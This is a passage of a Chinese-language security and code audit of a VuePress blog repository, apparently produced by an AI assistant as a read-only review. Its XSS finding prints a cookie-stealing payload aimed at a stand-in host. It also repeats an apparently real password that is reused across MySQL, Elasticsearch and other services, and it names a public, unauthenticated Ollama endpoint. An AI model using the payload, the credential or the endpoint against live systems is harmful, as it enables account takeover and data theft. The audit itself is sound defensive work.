- **位置**：[collections.ts:40-46](work-blog-website-frontend/docs/.vuepress/collections.ts#L40-L46)，第 43 行 `title: "学习集合", // + "_" + text`
- **问题**：自动生成的每个 doc 集合都用同一个标题，`text` 变量除了被注释掉的拼接之外没有用处，ESLint 的 `no-unused-vars` 会直接报。
- **影响**：侧边栏/集合页无法区分“编程语言”“数构算法”“业务服务”等；后续做搜索聚合也难分类。
- **风险等级**：低
- **修复**：`title: text` 或 `title: \`${text}集合\``；顺便把 `any` 换成 `NavbarItem` 类型。

#### BUG-17｜`8.动画特效` 的 README 标题写成了“视频剪辑”

- **位置**：[docs/8.动画特效/README.md:5](work-blog-website-frontend/docs/8.动画特效/README.md#L5)
- **问题**：目录叫“动画特效”，permalink 是 `/8.动画特效/`，一级标题却是 `# 视频剪辑`。
- **影响**：目录、导航、正文标题三处不一致；这大概率也是 `encrypt` 里那条 `/7.视频剪辑/` 的历史来源，改名时漏改的典型。
- **风险等级**：低
- **修复**：标题改回“动画特效”，同时按 SEC-01 清理加密规则。

#### BUG-19｜遗留日志、`alert`、整段注释代码

- **位置**：[collections.ts:48](work-blog-website-frontend/docs/.vuepress/collections.ts#L48)（`console.log(docConfigs)`）；[MusicPlayer.vue:145](work-blog-website-frontend/docs/.vuepress/components/MusicPlayer.vue#L145)、[MusicPlayer.vue:230](work-blog-website-frontend/docs/.vuepress/components/MusicPlayer.vue#L230)、[MusicPlayer.vue:341](work-blog-website-frontend/docs/.vuepress/components/MusicPlayer.vue#L341)；`alert` 在 [MusicPlayer.vue:127](work-blog-website-frontend/docs/.vuepress/components/MusicPlayer.vue#L127)、[MusicPlayer.vue:156](work-blog-website-frontend/docs/.vuepress/components/MusicPlayer.vue#L156)、[MusicPlayer.vue:197](work-blog-website-frontend/docs/.vuepress/components/MusicPlayer.vue#L197)、[MusicPlayer.vue:234](work-blog-website-frontend/docs/.vuepress/components/MusicPlayer.vue#L234)、[MusicPlayer.vue:306](work-blog-website-frontend/docs/.vuepress/components/MusicPlayer.vue#L306)；[CustomizationLayout.vue:3-24](work-blog-website-frontend/docs/.vuepress/layout/CustomizationLayout.vue#L3-L24)；[navbar.ts:8](work-blog-website-frontend/docs/.vuepress/navbar.ts#L8) 的 TODO。
- **问题**：构建日志被对象刷屏；生产代码用 `alert` 做错误提示；整段组件注册被注释，读者不知道到底启用了什么。
- **影响**：噪音、误导、体验差；排查问题时日志里全是配置对象。
- **风险等级**：低
- **修复**：日志删掉或降到 `debug`；`alert` 换成页面内提示；注释代码删掉（Git 历史里都有）。

#### BUG-20｜两处 CSS 写法不生效

- **位置**：[BulletinContent.vue:15-25](work-blog-website-frontend/docs/.vuepress/components/BulletinContent.vue#L15-L25)（scoped 样式里写 `:root`）；[index.css:9](work-blog-website-frontend/docs/.vuepress/styles/index.css#L9)、[index.css:11](work-blog-website-frontend/docs/.vuepress/styles/index.css#L11)、[index.css:13](work-blog-website-frontend/docs/.vuepress/styles/index.css#L13)（注释后多出分号）。
- **问题**：Vue 的 scoped 会给选择器加 `[data-v-xxx]`，变成 `:root[data-v-xxx]`，`html` 上永远没有这个属性，公告的自定义变量全部不生效；`index.css` 里 `/* ... */;` 的分号是无效声明，浏览器会忽略但属于脏写法。
- **影响**：公告样式调了半天没反应；样式文件可读性差。
- **风险等级**：低
- **修复**：公告变量放到全局样式文件（如 `styles/index.css` 的 `:root`），或改用主题提供的 bulletin 配置项；删掉多余分号。

### 2.4.疑似待验证项

这些我读到了“可疑”，但不足以直接定性，列出来是为了让修复排在验证之后，避免改错方向。

| 编号 | 位置                                                         | 疑点                                                         | 验证方法                                                     |
| :--- | :----------------------------------------------------------- | :----------------------------------------------------------- | :----------------------------------------------------------- |
| P-01 | [plume.config.ts:11](work-blog-website-frontend/docs/.vuepress/plume.config.ts#L11) | `logo: './logo.svg'` 是相对路径，子页面可能请求 `/4.业务服务/logo.svg` 而 404 | 打开任意子页面看 Network；如果 404 改成 `/logo.svg`          |
| P-02 | [navbar.ts:16](work-blog-website-frontend/docs/.vuepress/navbar.ts#L16) | `/FRIENDS.md` 是否被路由解析，还是直接 404                   | `npm run docs:dev` 后点“友链”，看 URL 与控制台               |
| P-03 | [config.ts:68-78](work-blog-website-frontend/docs/.vuepress/config.ts#L68-L78) | Giscus 配置里的 `comment: true` 是否为合法字段；未配置 `theme`，暗色模式可能仍是亮色评论框 | 对照 plume 类型定义/文档，线上切换暗色看评论框               |
| P-04 | 根 [package.json](package.json)                              | `@iconify/json` 缺失是否会让 CI 构建失败                     | 干净环境 `npm ci && npm run docs:build`                      |
| P-05 | [client.ts:45](work-blog-website-frontend/docs/.vuepress/client.ts#L45) | `ant-design-vue` 是否真的进了所有页面的主包                  | 构建后用 `rollup-plugin-visualizer` 或直接看 `dist/assets` 体积 |
| P-06 | [config.ts:64-65](work-blog-website-frontend/docs/.vuepress/config.ts#L64-L65) | 本地搜索索引体积、是否拖慢首屏                               | 看 `dist` 下搜索索引文件大小，弱网测一次                     |
| P-07 | [AIChatDrawer.vue:189](work-blog-website-frontend/docs/.vuepress/components/AIChatDrawer.vue#L189) | `11434` 是否公网可达；`OLLAMA_ORIGINS` 是否被改成 `*`        | 服务器 `curl -I http://127.0.0.1:11434`；浏览器 Network 看混合内容/CORS 报错 |
| P-08 | [config.ts:58-62](work-blog-website-frontend/docs/.vuepress/config.ts#L58-L62) | `autoFrontmatter` 构建时会不会改写源文件（permalink/createTime） | 构建后 `git status`，有 diff 就要决定是否提交                |
| P-09 | [plume.config.ts:39-45](work-blog-website-frontend/docs/.vuepress/plume.config.ts#L39-L45) | `BulletinContent` 已注册但 `bulletin` 配置没有引用它，公告内容是否显示 | 构建后看公告区域实际内容                                     |
| P-10 | [Calendar.vue:78-81](work-blog-website-frontend/docs/.vuepress/components/Calendar.vue#L78-L81) | 组件在 `setup` 里 `new Date()`，若启用会有 SSR/水合不一致    | 重新接线后看控制台 hydration warning                         |

## 3.安全漏洞清单

### 3.1.高危

#### SEC-01｜三条加密规则全部落空，受保护内容实际公开

- **位置**：[config.ts:35-41](work-blog-website-frontend/docs/.vuepress/config.ts#L35-L41)
- **证据**：规则写的是：

```ts
encrypt: {
  rules: {
    '/6.素材处理/': 'Qwe54188_',
    '/7.视频剪辑/': 'Qwe54188_',
    '/8.立体建设/': 'Qwe54188_',
  }
}
```

而实际集合与 permalink 是（各 `README.md` 第 3 行）：

```text
/6.视频拍摄/   /7.素材处理/   /8.动画特效/   /9.立体建模/
```

`/6.素材处理/`、`/7.视频剪辑/`、`/8.立体建设/` 三个目录在仓库里都不存在（`7.素材处理` 的编号也错成了 `6`）。
- **问题**：主题按页面路径前缀匹配规则，一个都不命中，所以没有任何页面被加密。作者以为锁上的“视频拍摄、素材处理、动画特效”全部可匿名访问；`9.立体建模` 那 `389MB` 内容同样从未受保护。
- **影响**：内容保护目标完全失效；更危险的是“以为已经保护”的心理，后续可能把真正敏感的材料放进去。
- **风险等级**：高
- **修复**：

```ts
encrypt: {
  rules: {
    '/6.视频拍摄/': '独立随机口令',
    '/7.素材处理/': '独立随机口令',
    '/8.动画特效/': '独立随机口令',
  }
}
```

并且加一条构建期断言，避免下次改名再悄悄失效：

```ts
const protectedDirs = ['/6.视频拍摄/', '/7.素材处理/', '/8.动画特效/']
const collectionDirs = collections.map(c => c.dir)
for (const dir of protectedDirs) {
  if (!collectionDirs.includes(dir)) {
    throw new Error(`[encrypt] 规则目录不存在：${dir}`)
  }
}
```

> [!IMPORTANT]
> 补充：**静态站点的“加密”只是混淆，不是访问控制。** 口令会进入构建配置，前端拿到哈希后可以离线暴力破解，而且这个仓库是公开的。真要保护内容，必须把内容放到需要服务端鉴权的地方：Cloudflare Access、Caddy `basicauth`、Nginx `auth_basic`，或者干脆不要放进公开仓库。这条比“换一个更长的口令”重要得多。

#### SEC-02｜站点口令明文入库，并与多个系统口令复用

- **位置**：[config.ts:37-39](work-blog-website-frontend/docs/.vuepress/config.ts#L37-L39)；文档正文中同一字符串共 `16` 处、分布在 `7` 个文件，例如：
  - [001_2024_01_21_ljp_MySQL.md:218](work-blog-website-frontend/docs/4.业务服务/2.存储服务/001_2024_01_21_ljp_MySQL.md#L218)
  - [007_2025_12_29_ljp_搜索框架.md:60](work-blog-website-frontend/docs/4.业务服务/20.其他服务/007_2025_12_29_ljp_搜索框架.md#L60)、[同文件:506](work-blog-website-frontend/docs/4.业务服务/20.其他服务/007_2025_12_29_ljp_搜索框架.md#L506)
  - [002_2026_11_08_ljp_wordpress.md:711](work-blog-website-frontend/docs/5.开发方向/7.文档开发/002_2026_11_08_ljp_wordpress.md#L711)
  - [008_2025_12_29_ljp_流控框架.md:127](work-blog-website-frontend/docs/4.业务服务/20.其他服务/008_2025_12_29_ljp_流控框架.md#L127)
- **问题**：站点加密口令、MySQL `MYSQL_ROOT_PASSWORD`、Elasticsearch `ELASTIC_PASSWORD`、WordPress `DB_PASSWORD`、Sentinel 控制台口令全部是同一个 `Qwe54188_`，并且明文写在公开仓库和博客文章里。
- **影响**：如果这些服务还在用该口令，等于把数据库、搜索、后台、监控的控制权一起公开；即使服务已下线，口令复用本身也是高风险习惯。删文件不能消除 git 历史，必须轮换。
- **风险等级**：高
- **修复**：
  1. 先把仍在使用的 MySQL/ES/WordPress/Sentinel/Ollama 口令全部轮换，再改仓库（顺序反了会出现“改完配置、旧服务还在用旧口令”的空窗）。
  2. 站点加密口令换独立随机值；但请同时接受 SEC-01 的结论：静态加密不构成访问控制。
  3. 文章里的示例统一改成占位符，例如 `MYSQL_ROOT_PASSWORD: ${MYSQL_ROOT_PASSWORD}`，并加一句“示例请勿直接使用”。
  4. 如需清理 git 历史，用 `git filter-repo` 重写并强制推送，提前通知所有协作者重新克隆。

#### SEC-03｜`v-html` 渲染未净化，XSS 只差一行注册

- **位置**：[AIChatDrawer.vue:38](work-blog-website-frontend/docs/.vuepress/components/AIChatDrawer.vue#L38)、[AIChatDrawer.vue:48](work-blog-website-frontend/docs/.vuepress/components/AIChatDrawer.vue#L48)、[AIChatDrawer.vue:161-162](work-blog-website-frontend/docs/.vuepress/components/AIChatDrawer.vue#L161-L162)；[MdContribute.vue:35](work-blog-website-frontend/docs/.vuepress/components/MdContribute.vue#L35)、[MdContribute.vue:106-117](work-blog-website-frontend/docs/.vuepress/components/MdContribute.vue#L106-L117)
- **问题**：`marked` 从 v5 起不再内置 sanitize，默认放行原始 HTML；`renderMarkdown` 的结果直接进 `v-html`。`MdContribute` 是手写正则替换，连代码块里的 `<` 都不转义。构造 `<img src=x onerror="fetch('//evil/?c='+document.cookie)">` 即可执行。
- **影响**：AI 回复可以被提示注入写入脚本，窃取 `localStorage`、伪造登录框、篡改页面；上传的 Markdown 同理。当前 `AIChatDrawer` 未注册、`MdContribute` 未接线，所以**风险是“接通即触发”**——而接通恰恰是 BUG-01 要修的事，等于修一个 bug 引入另一个。
- **风险等级**：高（潜在）
- **修复**：用 `DOMPurify`（锁文件里已有传递依赖 `3.3.1`，但请显式加到 `dependencies`，别依赖幻影依赖）：

```ts
import DOMPurify from 'dompurify'
import { marked } from 'marked'

marked.setOptions({ gfm: true, breaks: true })
const renderMarkdown = (text: string) =>
  DOMPurify.sanitize(marked.parse(text || '') as string, { USE_PROFILES: { html: true } })
```

再加一条 CSP 作为第二道防线（见 SEC-06）。

#### SEC-04｜公网 Ollama 无鉴权、无 TLS

- **位置**：[AIChatDrawer.vue:187-190](work-blog-website-frontend/docs/.vuepress/components/AIChatDrawer.vue#L187-L190)、[AIChatDrawer.vue:205-210](work-blog-website-frontend/docs/.vuepress/components/AIChatDrawer.vue#L205-L210)
- **问题**：生产地址 `http://edtechhub.com.cn:11434` 直接暴露 Ollama 的 `/api/generate`；没有鉴权、没有限流、没有 TLS，模型名写死 `llama3:8b-instruct-q4_0`，超时 `30s`。
- **影响**：
  - 任何人只要知道这个地址，就能用你的 GPU 跑任意 prompt，属于资源盗用；
  - prompt 和回复明文过公网，中间人可读；
  - 站点是 HTTPS，浏览器会先拦混合内容，功能本身也不可用（BUG-02）。
- **风险等级**：高
- **修复**：见 BUG-02 的同源反代方案；额外要求：
  - 防火墙只允许反向代理所在主机访问 `11434`；
  - 反代层加 `rate_limit`（Caddy 需要插件）或 Cloudflare Rate Limiting；
  - 明确 `OLLAMA_HOST=127.0.0.1`，不要监听 `0.0.0.0`；
  - 如果这个功能只是演示，直接从生产站点下线，别留一个公开的 GPU 入口。

#### SEC-05｜文章正文公开数据库与中间件口令

- **位置**：同 SEC-02 的 `7` 个文件、`16` 处；典型是 [038_ljp_2024_08_06_容器隔离软件.md:4131](work-blog-website-frontend/docs/3.系统网络/1.基本操作/038_ljp_2024_08_06_容器隔离软件.md#L4131) 的 `MYSQL_ROOT_PASSWORD` 和 [007_2025_12_29_ljp_搜索框架.md:682-684](work-blog-website-frontend/docs/4.业务服务/20.其他服务/007_2025_12_29_ljp_搜索框架.md#L682-L684) 的 `curl -u elastic:Qwe54188_`。
- **问题**：教程为了“能直接复制运行”，把真实部署口令写进正文；这些文章又是公开站点内容。
- **影响**：和 SEC-02 叠加，形成“站点口令 = 数据库口令 = 搜索口令”的连锁暴露；读者也可能直接拿这些口令去扫公网服务。
- **风险等级**：高（条件性：取决于这些服务是否仍在线、是否仍用该口令）
- **修复**：统一替换为环境变量占位；在文章开头加一段安全提示；把“示例口令”和“真实口令”彻底分开。已经公开的口令按 SEC-02 的流程轮换。

### 3.2.中危

#### SEC-06｜缺少安全响应头，且全局 CORS 放开

- **位置**：[Caddyfile](work-blog-website-frontend/Caddyfile) 全文；[config.ts:20](work-blog-website-frontend/docs/.vuepress/config.ts#L20)（favicon 外链）
- **问题**：没有 `Content-Security-Policy`、`Strict-Transport-Security`、`X-Frame-Options`/`frame-ancestors`、`Referrer-Policy`；`Access-Control-Allow-Origin *` 对所有响应生效。
- **影响**：XSS 没有第二道防线；站点可被任意 iframe 嵌套（点击劫持）；任意站点可跨域读取静态内容（内容本身公开，风险有限，但没有必要）。
- **风险等级**：中
- **修复**：先加低风险头（见 BUG-03 片段），CSP 用 `Content-Security-Policy-Report-Only` 跑一周，收集完再转正式。注意 Giscus 会加载 `giscus.app` 的 iframe 和脚本，CSP 需要放行 `frame-src https://giscus.app`、`script-src https://giscus.app`，并给 `style-src` 留 `'unsafe-inline'`（主题内联样式较多）。

#### SEC-07｜依赖漏洞未审计

- **位置**：[work-blog-website-frontend/package.json:18-39](work-blog-website-frontend/package.json#L18-L39)；无 `.github/dependabot.yml`
- **问题**：本次无法执行 `npm audit`（没有 `node_modules`、registry 不可达），所以不能给出 CVE 结论；从依赖面看，`vuepress`/`plume` 都是 RC，`mermaid`、`echarts`、`ant-design-vue` 体积大、传递依赖多，属于需要持续关注的类型。
- **影响**：未知；但没有审计机制本身就是风险。
- **风险等级**：中
- **状态**：未覆盖，不是“已确认无漏洞”，请按下面命令补测：

```bash
cd work-blog-website-frontend
npm ci
npm audit --omit=dev
npm audit
npx depcheck
```

修复建议：加 Dependabot（`npm` 生态，weekly），升级前先跑 `docs:build` + 链接检查。

#### SEC-08｜发布链路的供应链风险

- **位置**：[deploy.yml:41](.github/workflows/deploy.yml#L41)（`crazy-max/ghaction-github-pages@v4` 用 tag 而非 SHA）；[package.json:16](work-blog-website-frontend/package.json#L16)（`npx vp-update` 拉最新）；[deploy.yml](.github/workflows/deploy.yml) 未声明 `permissions`
- **问题**：第三方 Action 没有固定 commit SHA，上游被投毒或 tag 被移动时，CI 会执行未知代码；`GITHUB_TOKEN` 默认权限取决于仓库设置，可能比部署所需更大；`npx vp-update` 每次拉最新包。
- **影响**：最坏情况是仓库被写入或 `gh-pages` 被篡改。
- **风险等级**：中
- **修复**：

```yaml
permissions:
  contents: write

concurrency:
  group: pages
  cancel-in-progress: true

steps:
  # 固定到 commit SHA，注释版本号方便升级
  - uses: crazy-max/ghaction-github-pages@<commit-sha> # v4.x
```

`vp-update` 改成显式版本，例如 `npx vp-update@x.y.z`，并只在本地手动执行。

### 3.3.低危

#### SEC-09｜`target="_blank"` 没有 `rel`

- **位置**：[AIChatDrawer.vue:23](work-blog-website-frontend/docs/.vuepress/components/AIChatDrawer.vue#L23)、[BulletinContent.vue:8](work-blog-website-frontend/docs/.vuepress/components/BulletinContent.vue#L8)、[plume.config.ts:72](work-blog-website-frontend/docs/.vuepress/plume.config.ts#L72)、[MdContribute.vue:114](work-blog-website-frontend/docs/.vuepress/components/MdContribute.vue#L114)
- **问题**：新标签页打开外部链接时未声明 `rel`。
- **影响**：现代浏览器默认 `noopener`，风险很低；但 `MdContribute` 生成的链接来自用户输入，`javascript:` 协议也没过滤（见 BUG-12），这两点叠加仍需修。
- **风险等级**：低
- **修复**：统一加 `rel="noopener noreferrer"`；链接渲染前校验协议白名单（`http`、`https`、`mailto`）。

## 4.优化建议（按收益/成本排序）

### 4.1.收益/成本总表

| 编号   | 优先级 | 改哪里                                                       | 怎么改                                                       | 收益                       | 成本    |
| :----- | :----- | :----------------------------------------------------------- | :----------------------------------------------------------- | :------------------------- | :------ |
| OPT-01 | P0     | [Caddyfile](work-blog-website-frontend/Caddyfile)            | 加 `encode zstd gzip`；HTML `no-cache`，hash 资源 `immutable`；修 404 | 首屏体积下降、发布不再白屏 | 30 分钟 |
| OPT-02 | P0     | `public/` 与文章资源                                         | 删 `mqtt.mp4` 等 52MB 零引用文件                             | 构建、部署、克隆全变快     | 10 分钟 |
| OPT-03 | P1     | 10 个组件                                                    | 删 6 个死组件；移除 `TestAntdUI` 全局注册                    | 主包明显变小，维护面收敛   | 半天    |
| OPT-04 | P1     | 图片资产                                                     | 存量压到 1600px + WebP，规范写入贡献流程                     | 单篇从 389MB 降到几十 MB   | 1-2 天  |
| OPT-05 | P1     | [config.ts](work-blog-website-frontend/docs/.vuepress/config.ts)、[collections.ts](work-blog-website-frontend/docs/.vuepress/collections.ts)、[navbar.ts](work-blog-website-frontend/docs/.vuepress/navbar.ts) | 目录路径收敛到一个常量，加密规则由它生成                     | 根治 SEC-01/BUG-06 的漂移  | 2 小时  |
| OPT-06 | P2     | 根目录工程配置                                               | 加 `tsconfig.json`、ESLint、`vue-tsc --noEmit`、CI 校验      | 类型错误在提交前暴露       | 1 天    |
| OPT-07 | P2     | [deploy.yml](.github/workflows/deploy.yml)                   | `npm ci` + 缓存 + PR 构建 + `permissions` + 并发控制         | 构建可复现、PR 可验证      | 1 小时  |
| OPT-08 | P2     | [Dockerfile](work-blog-website-frontend/Dockerfile)          | 多阶段构建 + `.dockerignore` + 非 root                       | 镜像可复现、上下文变小     | 2 小时  |
| OPT-09 | P2     | [package.json:14](work-blog-website-frontend/package.json#L14) | 去掉 `--clean-cache --clean-temp`，让 `cache: 'filesystem'` 生效 | 增量构建从分钟级降到秒级   | 5 分钟  |
| OPT-10 | P3     | `docs` 内容                                                  | 图片尺寸语法、封面图压缩、外链图片本地化                     | 列表页和详情页更快         | 持续    |
| OPT-11 | P3     | 搜索索引                                                     | 按集合拆分或懒加载，评估索引体积                             | 首屏更轻                   | 1 天    |
| OPT-12 | P3     | 内容模板                                                     | 加图片规范、frontmatter 校验、链接检查（lychee）             | 防止问题回潮               | 持续    |

### 4.2.最值得先做的四件事

#### OPT-01｜Caddy 一行压缩 + 缓存分层

具体配置见 BUG-03。这里只强调一点：**当前 Caddy 没有 `encode` 指令，所有 JS/CSS/HTML 都是明文传输**。对 `355` 篇文章的文档站来说，这是性价比最高的一处改动，改完可以用下面的命令验收：

```bash
curl -s -H "Accept-Encoding: gzip" -I https://wbw.edtechhub.com.cn/assets/xxx.js | grep -i content-encoding
# 期望：content-encoding: gzip
```

#### OPT-02｜先删再谈优化

`mqtt.mp4` 一个文件就 `45MB`，全仓库零引用；`music.*`、`artistic_*`、`background.jpg`、`pexels_startup_stock_photos.jpg` 也只被未接线组件引用。先把这些清掉，`public` 从 `53MB` 降到 `8MB` 左右，构建和部署立刻轻一截，再谈图片压缩才有意义。

#### OPT-03｜把演示组件请出主包

`TestAntdUI` 在 [blog/README.md:582](work-blog-website-frontend/docs/blog/README.md#L582) 只是语法演示，却通过 [client.ts:45](work-blog-website-frontend/docs/.vuepress/client.ts#L45) 全局注册，导致 `ant-design-vue` 整套进主包。两种改法：

- 删掉这个组件和 `ant-design-vue` 依赖（推荐，文档站不需要 UI 库）；
- 保留演示就改成局部注册 + 动态 `import()`，只在 `/blog/` 页加载。

`AIChatDrawer` 同理，接通时用 `defineAsyncComponent` 懒加载，别让每个读者都为没点开的抽屉付费。

#### OPT-05｜配置单一来源

现在“目录”这一事实被抄了三份：navbar 的 `link`、collections 的 `dir`、encrypt 的 `rules`。SEC-01 就是三份不同步的结果。建议只保留一份：

```ts
// docs/.vuepress/catalog.ts
export const CATALOG = [
  { text: '编程语言', dir: '/1.编程语言/' },
  { text: '数构算法', dir: '/2.数构算法/' },
  // ...
] as const

export const PROTECTED = ['/6.视频拍摄/', '/7.素材处理/', '/8.动画特效/'] as const
```

`navbar` 从这里生成 `link: \`${dir}README.md\``，`collections` 从 `dir` 生成，`encrypt` 从 `PROTECTED` 生成，并在构建时断言 `PROTECTED ⊆ CATALOG`。这样改名只需要动一处，漂移在构建期就会报错。

## 5.修复优先级与推进顺序

### 5.1.排期表

| 阶段 | 时间           | 任务                                                         | 验收标准                                                     |
| :--- | :------------- | :----------------------------------------------------------- | :----------------------------------------------------------- |
| P0   | 今天（≤2h）    | 轮换所有复用口令（SEC-02/05）；修正 encrypt 路径（SEC-01）；Caddy 缓存+压缩+404（BUG-03/04）；`docsDir`（BUG-05）；删除 `mqtt.mp4`（BUG-08） | 口令全部更新；`curl -I` 看到 `no-cache`/`gzip`/`404`；编辑链接能打开 |
| P1   | 本周（1-2 天） | 决定 AI 功能去留（BUG-01/02、SEC-04）；接通则先做同源反代 + XSS 净化（SEC-03）；清理死组件与假功能（BUG-12/13/16/17/18）；修 build.sh 与 Dockerfile（BUG-09/15）；CI 加固（BUG-14、SEC-08） | `/blog/` 无 `Failed to resolve component`；`docker build` 在干净环境成功；CI 使用 `npm ci` 且 PR 有构建 |
| P2   | 两周           | 图片压缩与迁移（BUG-07、OPT-04）；依赖审计与升级（SEC-07）；tsconfig/ESLint/typecheck（OPT-06）；构建缓存（OPT-09） | 单篇图片总量下降 80%；`npm audit` 无 high；`vue-tsc --noEmit` 通过 |
| P3   | 一个月         | 内容规范、图片门禁、链接检查、搜索索引评估（OPT-10/11/12）   | 新增文章自动过检查；站内死链 0                               |

### 5.2.推进顺序与依赖关系

1. **先决定“哪些内容需要保护”**，再动 encrypt。这个决定会反过来影响目录结构、是否公开仓库、是否上反代，先改代码再想这件事会白改。
2. **先轮换口令，再改配置**。顺序反了会出现“仓库改完、线上服务还在用旧口令”的空窗。
3. **先稳发布链路，再动前端**。Caddy、Docker、CI 是地基；在“发布可能推旧产物”的状态下修前端，等于在流沙上盖楼。
4. **AI 功能最后接通**。它依赖反代、鉴权、HTTPS、XSS 净化四件事，任何一件没做完都不要注册组件。
5. **图片治理可以并行**。它不阻塞发布，但越晚做成本越高，建议本周就排人。

### 5.3.验收与回归清单

发布前至少跑完这些：

```bash
# 1. 干净环境构建
cd work-blog-website-frontend
npm ci
npm run docs:build
git status --porcelain   # 期望无意外改动（见 P-08）

# 2. 依赖审计
npm audit --omit=dev

# 3. 死链检查（lychee 示例）
lychee --offline docs  # 或对构建后的 dist 跑
```

```bash
# 4. 线上响应头与状态码
curl -sI https://wbw.edtechhub.com.cn/index.html | grep -i cache-control
curl -sI https://wbw.edtechhub.com.cn/assets/任意.js | grep -i -E "cache-control|content-encoding"
curl -s -o /dev/null -w "%{http_code}\n" https://wbw.edtechhub.com.cn/not-exist
```

浏览器侧：

- `/blog/` 控制台没有 `Failed to resolve component`；
- 暗色模式下评论框、公告、代码块显示正常；
- 移动端点开 `9.立体建模` 那篇，首屏不出现长时间白屏；
- 点“编辑此页”能到 GitHub 对应文件；
- 点“友链”能到 `/friends/`。

### 5.4.本次体检的边界

- 本次只读，没有修改任何文件，`git status` 保持干净，没有提交。
- 结论全部来自静态阅读与配置核对；凡是需要运行时才能确认的，已经单独列进 2.4 和 1.4，没有混进“已确认”。
- 依赖漏洞、真实打包体积、线上缓存行为这三块，需要补跑 `npm ci`/`npm audit`/`docs:build` 后再下最终结论。
- 如果要我排第一件事，我会先处理 SEC-01 和 SEC-02：它决定了这个站点到底是一个“公开博客”，还是一个“带锁的公开博客”。锁如果本来就是开的，后面所有优化都只是装修。